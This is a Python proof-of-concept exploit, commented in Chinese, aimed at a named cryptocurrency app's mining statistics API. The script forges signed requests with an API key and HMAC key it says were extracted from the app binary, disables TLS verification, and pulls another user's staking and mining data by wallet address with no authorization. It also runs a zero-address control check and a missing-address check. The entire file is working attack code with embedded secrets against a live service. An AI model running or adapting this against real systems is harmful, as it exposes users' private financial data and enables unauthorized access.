# BitTap /mining/app/v1/miner/statistic —— 无 Authorization 按 address 读取任意用户挖矿资产（IDOR）
# 用法: python3 poc.py 0xf5302723ea6d0506b0473bebb66cce4f3774478a [HOST]
# 前置: 从目标 APK libapp.so 现取签名材料（下方为某版本示例，可能随版本变化）

import sys, ssl, json, time, random, string, hmac, hashlib
import urllib.request, urllib.error

VICTIM = sys.argv[1]
HOST   = (sys.argv[2] if len(sys.argv) > 2 else "https://app.bittap.com").rstrip("/")

APIKEY = "bta6g7e4bxmsqh3o4"          # X-BT-APIKEY  <- strings libapp.so 现取
KEY    = b"5qow0auj7n0kwoz9"          # HMAC key      <- 同上
UA     = "Mozilla/5.0 (Linux; Android 13) okhttp/4.9.0"

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
OP = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                 urllib.request.HTTPSHandler(context=ctx))

def nonce16():
    return "".join(random.choice(string.ascii_letters + string.digits) for _ in range(16))

def get(path, query):
    """query: 已排序/原样的查询串（canonical 必须与 URL 上的一致）"""
    ts = str(int(time.time() * 1000))
    nc = nonce16()
    canon = (query + "&" if query else "&") + "timestamp=%s&nonce=%s" % (ts, nc)
    sig = hmac.new(KEY, canon.encode(), hashlib.sha256).hexdigest()
    url = HOST + path + ("?" + query if query else "")
    req = urllib.request.Request(url, headers={
        "X-BT-APIKEY": APIKEY, "X-BT-SIGN": sig, "X-BT-NONCE": nc,
        "X-BT-TS": ts, "Client-Type": "app", "Accept": "application/json",
        "User-Agent": UA,
    })
    try:
        with OP.open(req, timeout=30) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

P = "/mining/app/v1/miner/statistic"

# a) 阴性/零值对照：零地址
st, txt = get(P, "address=0x0000000000000000000000000000000000000000")
print("[a] zero-address -> %s %s" % (st, txt[:220]))

# b) 真实地址（横向读取）
st, txt = get(P, "address=" + VICTIM)
print("[b] victim       -> %s len=%d" % (st, len(txt)))
if txt.lstrip().startswith("{"):
    d = json.loads(txt).get("data") or {}
    print("    myTotalPower=%s stakedAmount=%s stakeDays=%s details=%s" % (
        d.get("myTotalPower"),
        (d.get("stakeInfo") or {}).get("stakedAmount"),
        (d.get("stakeInfo") or {}).get("stakeDays"),
        len(d.get("details") or [])))

# c) 省略 address：证明参数校验在鉴权之前、无会话默认身份
st, txt = get(P, "")
print("[c] no-address   -> %s %s" % (st, txt[:220]))